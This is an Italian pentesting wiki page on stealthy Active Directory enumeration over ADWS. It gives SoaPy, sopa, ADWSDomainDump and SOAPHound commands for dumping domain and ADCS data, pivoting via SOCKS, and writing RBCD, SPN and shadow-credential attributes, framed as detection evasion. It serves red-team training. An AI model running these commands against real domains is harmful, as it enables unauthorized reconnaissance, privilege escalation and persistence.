# <span class="translation-source-anchor" id="active-directory-web-services-adws-enumeration--stealth-collection"></span>Enumerazione di Active Directory Web Services (ADWS) e raccolta furtiva

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="what-is-adws"></span>Che cos'è ADWS?

Active Directory Web Services (ADWS) è **abilitato per impostazione predefinita su ogni controller di dominio da Windows Server 2008 R2** e resta in ascolto sulla porta TCP **9389**.  Nonostante il nome, **non viene utilizzato HTTP**.  Il servizio espone invece dati in stile LDAP tramite uno stack di protocolli proprietari di framing .NET:<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>

* MC-NBFX → MC-NBFSE → MS-NNS → MC-NMF

Poiché il traffico è incapsulato in questi frame SOAP binari e viaggia su una porta insolita, **è molto meno probabile che l'enumerazione tramite ADWS venga ispezionata, filtrata o rilevata tramite firme rispetto al traffico LDAP/389 e 636 classico**.  Per gli operatori questo significa:<sup>[[1]](#references)[[7]](#references)</sup>

* Ricognizione più furtiva: i team blu spesso si concentrano sulle query LDAP.
* Possibilità di raccogliere dati da **host non Windows (Linux, macOS)** inoltrando 9389/TCP tramite un proxy SOCKS.
* Gli stessi dati che si otterrebbero tramite LDAP (utenti, gruppi, ACL, schema ecc.) e la possibilità di eseguire **scritture** (ad es. `msDs-AllowedToActOnBehalfOfOtherIdentity` per **RBCD**).

Le interazioni con ADWS sono implementate tramite WS-Enumeration: ogni query inizia con un messaggio `Enumerate` che definisce il filtro/attributi LDAP e restituisce un GUID `EnumerationContext`, seguito da uno o più messaggi `Pull` che restituiscono dati fino alla finestra dei risultati definita dal server.<sup>[[7]](#references)</sup> I contesti scadono dopo circa 30 minuti, quindi gli strumenti devono suddividere i risultati in pagine o separare i filtri (query con prefisso per CN) per evitare di perdere lo stato.<sup>[[8]](#references)</sup> Quando si richiedono descrittori di sicurezza, specificare il controllo `LDAP_SERVER_SD_FLAGS_OID` per omettere le SACL, altrimenti ADWS omette semplicemente l'attributo `nTSecurityDescriptor` dalla risposta SOAP.

> NOTA: ADWS è utilizzato anche da molti strumenti RSAT con interfaccia grafica o PowerShell, quindi il traffico può confondersi con le legittime attività di amministrazione.

## <span class="translation-source-anchor" id="soapy--native-python-client"></span>SoaPy – client Python nativo

[SoaPy](https://github.com/logangoins/soapy) è una **reimplementazione completa dello stack del protocollo ADWS in puro Python**.  Crea i frame NBFX/NBFSE/NNS/NMF byte per byte, consentendo la raccolta da sistemi simili a Unix senza ricorrere al runtime .NET.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-features"></span>Funzionalità principali

* Supporta l'**instradamento tramite SOCKS** (utile dagli impianti C2).
* Filtri di ricerca dettagliati, identici a LDAP `-q '(objectClass=user)'`.
* Operazioni di **scrittura** mirate per RBCD, SPN, flag degli account e credenziali chiave.<sup>[[2]](#references)</sup>
* L'output di SOAPy può essere analizzato da **BOFHound** e importato in BloodHound.<sup>[[2]](#references)[[3]](#references)</sup>
* Flag `--parse` per rendere più leggibili i timestamp e `userAccountControl` quando serve una visualizzazione leggibile.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="targeted-collection-flags--write-operations"></span>Flag di raccolta mirata e operazioni di scrittura

SoaPy include opzioni selezionate che replicano le attività di ricerca LDAP più comuni tramite ADWS: `--users`, `--computers`, `--groups`, `--spns`, `--asreproastable`, `--admins`, `--constrained`, `--unconstrained`, `--rbcds`, oltre alle opzioni `--query` / `--filter` senza vincoli per query personalizzate. Abbinali a primitive di scrittura come `--rbcd <source>` (imposta `msDs-AllowedToActOnBehalfOfOtherIdentity`), `--spn <service/cn>` (predisposizione di SPN per Kerberoasting mirato) e `--asrep` (imposta `DONT_REQ_PREAUTH` in `userAccountControl`).<sup>[[2]](#references)</sup>

Esempio di ricerca mirata di SPN che restituisce solo `samAccountName` e `servicePrincipalName`:

```bash
SOAPy corp.local/alice:'Winter2025!'@dc01.corp.local \
      --spns -f samAccountName,servicePrincipalName --parse
```

Usa lo stesso host e le stesse credenziali per sfruttare subito i risultati: elenca gli oggetti già configurati per RBCD con `--rbcds`, quindi applica `--rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'` per predisporre una catena di Resource-Based Constrained Delegation (consulta [Resource-Based Constrained Delegation](resource-based-constrained-delegation.md) per la procedura completa di abuso).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="installation-operator-host"></span>Installazione (host dell'operatore)

Installa la versione corrente della CLI SOAPy dal repository upstream; nei sistemi Unix-like il nome dell'eseguibile distingue tra maiuscole e minuscole.<sup>[[2]](#references)[[9]](#references)</sup>

```bash
pipx install git+https://github.com/logangoins/SOAPy
```

### <span class="translation-source-anchor" id="ticket-only-collection-through-a-socks-pivot"></span>Raccolta basata solo su ticket tramite un pivot SOCKS

Se un accesso iniziale fornisce un ticket Kerberos ma nessuna password in chiaro, converti un ticket `.kirbi` in un `ccache` come descritto in [Pass the Ticket](pass-the-ticket.md), quindi configura SOAPy affinché usi quella cache. Un ticket per il servizio LDAP del DC può essere usato nel flusso di lavoro SOAPy ADWS documentato; instrada attraverso il pivot sia il traffico ADWS sia quello Kerberos.<sup>[[9]](#references)</sup>

```bash
KRB5CCNAME=ticket.ccache proxychains4 SOAPy -k \
  corp.local/alice@dc01.corp.local -q '(objectClass=computer)'
```

### <span class="translation-source-anchor" id="shadow-credentials-over-adws"></span>Credenziali shadow tramite ADWS

Se il principal corrente può scrivere l'attributo `msDS-KeyCredentialLink` dell'oggetto di destinazione, SOAPy può aggiungere una credenziale chiave tramite ADWS ed esportare il PFX corrispondente. Annota il DeviceID restituito per rimuovere con precisione la credenziale, invece di cancellare l'intero attributo. Usa il PFX per PKINIT, come spiegato in [Shadow Credentials](acl-persistence-abuse/shadow-credentials.md).<sup>[[10]](#references)</sup>

```bash
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds add --shadow-target targetuser
# After use, remove only the DeviceID returned by the add action:
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds remove --shadow-target targetuser --device-id '<DEVICE_ID>'
```

## <span class="translation-source-anchor" id="adwsdomaindump--ldapdomaindump-over-adws-linuxwindows"></span>ADWSDomainDump – LDAPDomainDump tramite ADWS (Linux/Windows)

* Fork di `ldapdomaindump` che sostituisce le query LDAP con chiamate ADWS sulla porta TCP/9389 per ridurre le rilevazioni basate sulle firme LDAP.
* Esegue un controllo iniziale di raggiungibilità sulla porta 9389, a meno che non venga specificato `--force` (salta il test se le scansioni delle porte sono rumorose o filtrate).
* Nel README è documentato un bypass riuscito, testato con Microsoft Defender for Endpoint e CrowdStrike Falcon.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Installazione

```bash
pipx install .
```

### <span class="translation-source-anchor" id="usage"></span>Utilizzo

```bash
adwsdomaindump -u 'thewoods.local\mathijs.verschuuren' -p 'password' -n 10.10.10.1 dc01.thewoods.local
```

In genere, l'output registra il controllo di raggiungibilità della porta 9389, il bind ADWS e l'inizio e la fine del dump:

```text
[*] Connecting to ADWS host...
[+] ADWS port 9389 is reachable
[*] Binding to ADWS host
[+] Bind OK
[*] Starting domain dump
[+] Domain dump finished
```

## <span class="translation-source-anchor" id="sopa---a-practical-client-for-adws-in-golang"></span>Sopa - Un client pratico per ADWS in Golang

Come soapy, [sopa](https://github.com/Macmod/sopa) implementa lo stack del protocollo ADWS (MS-NNS + MC-NMF + SOAP) in Golang ed espone flag da riga di comando per eseguire chiamate ADWS come:<sup>[[5]](#references)</sup>

* **Ricerca e recupero di oggetti** - `query` / `get`
* **Ciclo di vita degli oggetti** - `create [user|computer|group|ou|container|custom]` e `delete`
* **Modifica degli attributi** - `attr [add|replace|delete]`
* **Gestione degli account** - `set-password` / `change-password`
* e altri, come `groups`, `members`, `optfeature`, `info [version|domain|forest|dcs]`, ecc.

### <span class="translation-source-anchor" id="protocol-mapping-highlights"></span>Aspetti salienti della mappatura dei protocolli

* Le ricerche in stile LDAP vengono eseguite tramite **WS-Enumeration** (`Enumerate` + `Pull`), con proiezione degli attributi, controllo dell'ambito (Base/OneLevel/Subtree) e paginazione.
* Il recupero di un singolo oggetto utilizza **WS-Transfer** `Get`; per modificare gli attributi si usa `Put`, mentre per le eliminazioni si usa `Delete`.
* La creazione degli oggetti integrati utilizza **WS-Transfer ResourceFactory**; per gli oggetti personalizzati si usa una **IMDA AddRequest** basata su modelli YAML.
* Le operazioni sulle password sono azioni **MS-ADCAP** (`SetPassword`, `ChangePassword`).<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="unauthenticated-metadata-discovery-mex"></span>Individuazione dei metadati senza autenticazione (mex)

ADWS espone WS-MetadataExchange senza credenziali: è un modo rapido per verificare l'esposizione prima di autenticarsi:<sup>[[5]](#references)</sup>

```bash
sopa mex --dc <DC>
```

### <span class="translation-source-anchor" id="dnsdc-discovery--kerberos-targeting-notes"></span>Note sull'individuazione di DNS/DC e sulla selezione di Kerberos

Sopa può individuare i DC tramite SRV se `--dc` è omesso e viene specificato `--domain`. Esegue le query in questo ordine e utilizza la destinazione con la priorità più alta:<sup>[[5]](#references)</sup>

```text
_ldap._tcp.<domain>
_kerberos._tcp.<domain>
```

Dal punto di vista operativo, è preferibile usare un resolver controllato da un DC per evitare errori negli ambienti segmentati:

* Usare `--dns <DC-IP>` affinché **tutte** le ricerche SRV/PTR/dirette passino attraverso il DNS del DC.
* Usare `--dns-tcp` quando UDP è bloccato o le risposte SRV sono voluminose.
* Se `--dc` è un IP, sopa esegue sempre una ricerca **PTR inversa** : il filtro dell'indirizzo ADWS `wsa:To` richiede un FQDN anche senza Kerberos. Specificare direttamente un FQDN del DC se la zona inversa non è disponibile.<sup>[[5]](#references)</sup>

Esempio (IP + Kerberos, DNS forzato tramite il DC):

```bash
sopa info version --dc 192.168.1.10 --dns 192.168.1.10 -k --domain corp.local -u user -p pass
```

### <span class="translation-source-anchor" id="auth-material-options"></span>Opzioni per le credenziali

Oltre alle password in testo semplice, sopa supporta **hash NT**, **chiavi AES Kerberos**, **ccache** e **certificati PKINIT** (PFX o PEM) per l'autenticazione ADWS. Kerberos viene utilizzato automaticamente con `--aes-key`, `-c` (ccache) o le opzioni basate sui certificati.<sup>[[5]](#references)</sup>

```bash
# NT hash
sopa --dc <DC> -d <DOMAIN> -u <USER> -H <NT_HASH> query --filter '(objectClass=user)'

# Kerberos ccache
sopa --dc <DC> -d <DOMAIN> -u <USER> -c <CCACHE> info domain
```

### <span class="translation-source-anchor" id="custom-object-creation-via-templates"></span>Creazione di oggetti personalizzati tramite modelli

Per classi di oggetti arbitrarie, il comando `create custom` utilizza un modello YAML che viene convertito in una `AddRequest` IMDA:<sup>[[5]](#references)</sup>

* `parentDN` e `rdn` definiscono il contenitore e il DN relativo.
* `attributes[].name` supporta `cn` o il nome qualificato con namespace `addata:cn`.
* `attributes[].type` accetta `string|int|bool|base64|hex` oppure un `xsd:*` esplicito.
* **Non** includere `ad:relativeDistinguishedName` né `ad:container-hierarchy-parent`; sopa li inserisce automaticamente.
* I valori `hex` vengono convertiti in `xsd:base64Binary`; usa `value: ""` per impostare stringhe vuote.

## <span class="translation-source-anchor" id="soaphound--high-volume-adws-collection-windows"></span>SOAPHound – Raccolta AD ad alto volume (Windows)

[FalconForce SOAPHound](https://github.com/FalconForceTeam/SOAPHound) è un collector .NET che mantiene tutte le interazioni LDAP all'interno di ADWS e genera JSON compatibile con BloodHound v4. Crea una cache completa di `objectSid`, `objectGUID`, `distinguishedName` e `objectClass` una sola volta (`--buildcache`), poi la riutilizza per le passate ad alto volume `--bhdump`, `--certdump` (ADCS) o `--dnsdump` (DNS integrato in AD), così che solo circa 35 attributi critici escano dal DC. AutoSplit (`--autosplit --threshold <N>`) suddivide automaticamente le query in base al prefisso CN per rimanere al di sotto del timeout di 30 minuti di EnumerationContext nelle foreste di grandi dimensioni.<sup>[[8]](#references)</sup>

Flusso di lavoro tipico su una VM operatore aggiunta al dominio:

```powershell
# Build cache (JSON map of every object SID/GUID)
SOAPHound.exe --buildcache -c C:\temp\corp-cache.json

# BloodHound collection in autosplit mode, skipping LAPS noise
SOAPHound.exe -c C:\temp\corp-cache.json --bhdump --autosplit --threshold 1200 --nolaps -o C:\temp\BH-output

# ADCS & DNS enrichment for ESC chains
SOAPHound.exe -c C:\temp\corp-cache.json --certdump -o C:\temp\BH-output
SOAPHound.exe --dnsdump -o C:\temp\dns-snapshot
```

I JSON esportati si inseriscono direttamente nei flussi di lavoro SharpHound/BloodHound: consulta [la metodologia di BloodHound](bloodhound.md) per idee sulla creazione di grafi a valle. AutoSplit rende SOAPHound resiliente nelle foreste con milioni di oggetti, mantenendo il numero di query inferiore rispetto agli snapshot in stile ADExplorer.

## <span class="translation-source-anchor" id="stealth-ad-collection-workflow"></span>Flusso di lavoro per la raccolta AD stealth

Il flusso di lavoro seguente mostra come enumerare **gli oggetti di dominio e ADCS** tramite ADWS, convertirli in JSON per BloodHound e individuare percorsi di attacco basati su certificati, il tutto da Linux:

1. **Instrada un tunnel sulla porta 9389/TCP** dalla rete di destinazione alla tua macchina (ad es. tramite Chisel, Meterpreter, port forwarding dinamico SSH, ecc.). Instrada il client TCP grezzo tramite SOCKS con `proxychains4 SOAPy ...` (configura l'indirizzo SOCKS5 in `proxychains4.conf`); `HTTPS_PROXY` non instrada questo protocollo non HTTP.<sup>[[9]](#references)</sup>

2. **Raccogli l'oggetto del dominio radice:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -q '(objectClass=domain)' \
      | tee data/domain.log
```

3. **Raccogli gli oggetti relativi ad ADCS dal Configuration NC:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -dn 'CN=Configuration,DC=ludus,DC=domain' \
      -q '(|(objectClass=pkiCertificateTemplate)(objectClass=CertificationAuthority)(objectClass=pkiEnrollmentService)(objectClass=msPKI-Enterprise-Oid))' \
      | tee data/adcs.log
```

4. **Converti in formato BloodHound:**

```bash
bofhound -i data --zip   # produces BloodHound.zip
```

5. **Carica lo ZIP** nell'interfaccia grafica di BloodHound ed esegui query Cypher come `MATCH (u:User)-[:Can_Enroll*1..]->(c:CertTemplate) RETURN u,c` per individuare percorsi di escalation tramite certificati (ESC1, ESC8, ecc.).

### <span class="translation-source-anchor" id="writing-msds-allowedtoactonbehalfofotheridentity-rbcd"></span>Scrittura di `msDs-AllowedToActOnBehalfOfOtherIdentity` (RBCD)

Se hai accesso in scrittura all'oggetto computer di destinazione, usa l'azione RBCD di SOAPy invece di una stringa grezza del descrittore di sicurezza. Qui `WEBSRV01$` è la sorgente controllata e `FILE01$` è la destinazione il cui attributo viene modificato.<sup>[[2]](#references)</sup>

```bash
SOAPy ludus.domain/jdoe:'P@ssw0rd'@dc.ludus.domain \
      --rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'
```

Continua la catena Kerberos S4U in [Delega vincolata basata sulle risorse](resource-based-constrained-delegation.md).

## <span class="translation-source-anchor" id="tooling-summary"></span>Riepilogo degli strumenti

| Scopo | Strumento | Note |
|---------|------|-------|
| Enumerazione ADWS | [SoaPy](https://github.com/logangoins/soapy) | Python, SOCKS, lettura/scrittura |
| Dump ADWS ad alto volume | [SOAPHound](https://github.com/FalconForceTeam/SOAPHound) | .NET, prima la cache, modalità BH/ADCS/DNS |
| Importazione in BloodHound | [BOFHound](https://github.com/bohops/BOFHound) | Converte i log di SoaPy/ldapsearch |
| Compromissione dei certificati | [Certipy](https://github.com/ly4k/Certipy) | Può essere instradato tramite lo stesso SOCKS |
| Enumerazione ADWS e modifiche agli oggetti | [sopa](https://github.com/Macmod/sopa) | Client generico per interagire con endpoint ADWS noti: consente l'enumerazione, la creazione di oggetti, la modifica degli attributi e la modifica delle password |



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [SpecterOps – Assicurati di usare SOAP(y) – Guida per operatori alla raccolta furtiva di dati AD tramite ADWS](https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/)
- [2] [GitHub di SoaPy](https://github.com/logangoins/soapy)
- [3] [GitHub di BOFHound](https://github.com/bohops/BOFHound)
- [4] [GitHub di ADWSDomainDump](https://github.com/mverschu/adwsdomaindump)
- [5] [GitHub di Sopa](https://github.com/Macmod/sopa)
- [6] [Microsoft – Specifiche MC-NBFX, MC-NBFSE, MS-NNS, MC-NMF](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nbfx/)
- [7] [IBM X-Force Red – Enumerazione furtiva degli ambienti Active Directory tramite ADWS](https://logan-goins.com/2025-02-21-stealthy-enum-adws/)
- [8] [FalconForce – Strumento SOAPHound per raccogliere dati di Active Directory tramite ADWS](https://falconforce.nl/soaphound-tool-to-collect-active-directory-data-via-adws/)
- [9] [Wiki SOAPy – Ricognizione](https://github.com/logangoins/SOAPy/wiki/Recon)
- [10] [Wiki SOAPy – Post-sfruttamento](https://github.com/logangoins/SOAPy/wiki/Post%E2%80%90Exploitation)
{{#include ../../banners/hacktricks-training.md}}
